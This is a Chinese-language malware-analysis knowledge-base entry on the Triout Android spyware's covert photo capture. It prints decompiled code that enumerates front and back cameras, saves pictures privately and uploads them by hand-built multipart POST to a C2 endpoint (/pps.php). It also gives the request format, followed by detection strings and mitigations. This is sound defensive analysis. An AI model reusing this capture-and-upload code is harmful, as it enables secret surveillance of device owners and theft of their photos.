---
id: mobile-android-spyware-camera-facing-enum-takepicture-onpicturetaken-multipart-pps-upload
title: Android 间谍软件前后摄拍照外传：Camera.getNumberOfCameras + CameraInfo.facing 枚举（0 后置/1 前置），takePicture 回调 onPictureTaken 把 JPEG 存到 files/prefix/<id>-yyyy-MM-dd-hh-mm-ss，再由 HttpURLConnection 手工 multipart（boundary --******）POST /pps.php
type: scenario
domain: mobile
path: mobile/android
technique: spyware-camera-facing-enum-takepicture-multipart-upload
tags:
- mobile
- android
- spyware
- camera
- takepicture
- onpicturetaken
- multipart
- exfiltration
- triout
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1440
  verified_at: '2026-12-20T21:25:58+08:00'
  notes: 已对照原文与图 17-20 核对：Camera.getNumberOfCameras+CameraInfo.facing（1 前/0 后）枚举、onPictureTaken 存 files/prefix/<id>-yyyy-MM-dd-hh-mm-ss 后 new Thread(new ag(..))、multipart boundary ******（--******/--******--）、uploaded_file、1048576 分块、/pps.php 与 upcc.php 均与截图一致；原文表述差异已注明；残留示例 URL androidexample.com 属代码残留串非 C2，无真实 C2 IP/域名/邮箱与来源方/作者名。
url: /docs/mobile/android/mobile-android-spyware-camera-facing-enum-takepicture-onpicturetaken-multipart-pps-upload/
draft: false
kb_aliases:
- CameraInfo.facing 前后摄枚举
- onPictureTaken 自动拍照
- Camera.takePicture 木马拍照
- /pps.php 图片上传
- /upcc.php cam started
- multipart boundary ****** uploaded_file
- Triout 相机
---

## 一句话结论

Triout 间谍软件用 `Camera.getNumberOfCameras()` + `Camera.getCameraInfo(i, info)` 按 `CameraInfo.facing`（`1` 前置、`0` 后置）枚举摄像头，拍照后在 `Camera.PictureCallback.onPictureTaken(byte[] bArr, Camera camera)` 回调里把 JPEG 存到 `context.getFilesDir().getParent() + "/prefix/"` 下（文件名 `<设备ID>-yyyy-MM-dd-hh-mm-ss`），再起线程用 `HttpURLConnection` 手工拼 `multipart/form-data`（`boundary=******`，文件域 `uploaded_file`）POST 到 `/pps.php`；进入相机流程时还会以 `/upcc.php` 为目标起线程上报。

## 原理

- **前后摄枚举**（原文反编译片段）：

  ```java
  private int b() {                                  // 找前置摄像头
      int numberOfCameras = Camera.getNumberOfCameras();
      for (int i = 0; i < numberOfCameras; i++) {
          CameraInfo cameraInfo = new CameraInfo();
          Camera.getCameraInfo(i, cameraInfo);
          if (cameraInfo.facing == 1) return i;      // CameraInfo.CAMERA_FACING_FRONT
      }
      return -1;
  }
  private int c() {                                  // 找后置摄像头
      int numberOfCameras = Camera.getNumberOfCameras();
      for (int i = 0; i < numberOfCameras; i++) {
          CameraInfo cameraInfo = new CameraInfo();
          Camera.getCameraInfo(i, cameraInfo);
          if (cameraInfo.facing == 0) return i;      // CameraInfo.CAMERA_FACING_BACK
      }
      return -1;
  }
  ```

  两个方法按 `facing` 返回可用的前置/后置相机索引，`-1` 表示无该方向摄像头——恶意的"前后摄都能拍"就是靠这一枚举。
- **相机线程启动**：

  ```java
  c("cam started");
  String a = v.c().a();                              // 设备 ID（默认 "0"）
  this.b = "http://" + this.g + "/upcc.php";
  this.f = new Thread(new i(this, a));
  this.f.start();
  ```

  进入相机流程后以 `/upcc.php` 为目标起线程（原文未展开该线程内部语义）。
- **拍照回调落盘**：

  ```java
  public void onPictureTaken(byte[] bArr, Camera camera) {
      String a = v.c().a();
      File file = new File(context.getFilesDir().getParent() + "/prefix/");
      a("PhotoHandler called...");
      if (!(file.exists() || file.mkdirs())) { a("Can't create directory to save image."); }
      file = new File(file.getPath() + "/" + a + "-"
          + new SimpleDateFormat("yyyy-MM-dd-hh-mm-ss").format(new Date()));
      a = file.getPath();
      a(this.f, bArr, file);                         // 写 JPEG 字节
      a("Image is stored");
      new Thread(new ag(this, a)).start();           // 起线程上传
      a("New Image saved " + bArr.length + ": " + file.getPath());
  }
  ```

  JPEG 落在 `/data/data/<包名>/prefix/` 下，文件名为 `<设备ID>-yyyy-MM-dd-hh-mm-ss`（无扩展名），随后起 `ag` 线程上传。
- **手工 multipart 上传 `/pps.php`**：

  ```java
  public int b(String str) {
      this.b = "http://" + this.a + "/pps.php";
      String str2 = "\r\n"; String str3 = "--"; String str4 = "******";
      File file = new File(str);
      if (file.isFile()) {
          FileInputStream fileInputStream = new FileInputStream(file);
          HttpURLConnection httpURLConnection = (HttpURLConnection) new URL(this.b).openConnection();
          httpURLConnection.setDoInput(true); httpURLConnection.setDoOutput(true);
          httpURLConnection.setUseCaches(false);
          httpURLConnection.setRequestMethod("POST");
          httpURLConnection.setRequestProperty("Connection", "Keep-Alive");
          httpURLConnection.setRequestProperty("ENCTYPE", "multipart/form-data");
          httpURLConnection.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + str4);
          httpURLConnection.setRequestProperty("uploaded_file", str);
          DataOutputStream dataOutputStream = new DataOutputStream(httpURLConnection.getOutputStream());
          dataOutputStream.writeBytes("--******\r\n");
          dataOutputStream.writeBytes("Content-Disposition: form-data; name=\"uploaded_file\";filename=\"" + str + "\"\r\n");
          dataOutputStream.writeBytes("\r\n");
          int min = Math.min(fileInputStream.available(), 1048576);
          byte[] bArr = new byte[min];
          int read = fileInputStream.read(bArr, 0, min);
          while (read > 0) { dataOutputStream.write(bArr, 0, min);
              min = Math.min(fileInputStream.available(), 1048576);
              read = fileInputStream.read(bArr, 0, min); }
          dataOutputStream.writeBytes("\r\n");
          dataOutputStream.writeBytes("--******--\r\n"); // -- + ****** + -- + \r\n
          this.c = httpURLConnection.getResponseCode();
          if (this.c == 200) { a("File Upload Complete : "); }
      }
  }
  ```

  要点：`boundary=******`，分段以 `--******` 开头、关闭分界 `--******--`（`--`+`******`+`--`），文件域 `uploaded_file`，1MB（`1048576`）分块；代码里残留了抄自示例代码的字符串 `File Upload Completed... http://www.androidexample.com/media/uploads/service_lifecycle.png` 与 `Log.e("uploadFile", "Source File not exist : ...")`。
- **原文表述差异**：原文概述写"用户拍照后，发送照片到 C2"，相机小节写"APP 可以用前置和后置摄像头进行拍照"，代码（枚举 facing + `onPictureTaken` 落盘上传）对应的是应用主动调用 `takePicture` 的实现。

## 触发条件

- 应用获授 `CAMERA` 权限；设备存在前置或后置摄像头（`getNumberOfCameras() > 0`）。
- 恶意代码走相机流程（原文未展示 `takePicture` 调用点，只给出枚举、启动线程与结果回调）。
- C2 可达（明文 HTTP 80，硬编码 IP，与同家族 `/upcc.php`、`/pps.php` 同一主机）。

## 利用步骤

1. 静态审计：搜索 `Camera.getNumberOfCameras`、`CameraInfo`、`facing`、`takePicture`、`onPictureTaken`、`/prefix/`，确认前后摄枚举与落盘命名规则。
2. 搜索 `/pps.php`、`/upcc.php`、`uploaded_file`、`multipart/form-data;boundary=`、`1048576`，还原上传实现与边界串。
3. 在授权测试设备上安装样本并授予相机权限，触发拍照；`adb shell` 查看 `/data/data/<包名>/prefix/` 下 `<id>-yyyy-MM-dd-hh-mm-ss` 文件（JPEG）。
4. 抓包可见含 `boundary=******` 的 multipart POST `/pps.php`，文件域 `uploaded_file`；同时可见 `/upcc.php` 线程请求。
5. 用 `PhotoHandler called`、`cam started`、`Image is stored`、`File Upload Complete` 等日志/字符串做定位与检测特征。

## PoC

枚举 + 回调（最小化片段，见上"原理"）；multipart 请求形态：

```text
POST /pps.php HTTP/1.1
Connection: Keep-Alive
ENCTYPE: multipart/form-data
Content-Type: multipart/form-data;boundary=******
uploaded_file: <文件路径>

--******
Content-Disposition: form-data; name="uploaded_file";filename="<文件路径>"

<JPEG 字节，按 1MB 分块>
--******--
```

原文未给出完整的 `takePicture` 触发代码与真实抓包，以上代码取自原文反编译截图。

## 变体与关联

- 关联：[[mobile-android-triout-spyware-repackaged-php-endpoint-c2-profile]]（同家族 C2 端点与 multipart 上传全貌）；[[mobile-android-spyware-mediarecorder-call-recording-prefix-db2-post-callid]]（同家族通话录音）。
- 关联（其他拍照实现）：[[mobile-android-ahmyth-rat-static-command-map]]（`Camera.open(id)` 拍照后 `BitmapFactory` 解码、JPEG quality 20 经 Socket.IO 回传）；[[mobile-android-anubis-banker-command-map]]（银行木马 Camera 命令面）。
- 变体：上传可复用同家族 `/upcal.php` 的带 Context 重载（200 后删除本地文件）；文件名前缀可换成手机号/IMEI 等设备标识。

## 检测与防御

- **静态检测**：`CameraInfo` + `facing` 枚举、`onPictureTaken` 内拼接 `SimpleDateFormat("yyyy-MM-dd-hh-mm-ss")` 落盘到私有目录；字符串 `PhotoHandler called...`、`cam started`、`Image is stored`、`New Image saved`、`File Upload Complete`、`multipart/form-data;boundary=`、`/pps.php`、`/upcc.php`；残留的 `androidexample.com/media/uploads/service_lifecycle.png`。
- **动态检测**：无界面时相机被占用/闪光，私有目录出现无扩展名 JPEG；multipart 边界 `******` 与文件域 `uploaded_file` 的上行流量。
- **处置**：限制 `CAMERA` 权限授予；封禁 C2 端点与 IP；对疑似受害设备排查相册/私有目录与上传记录。
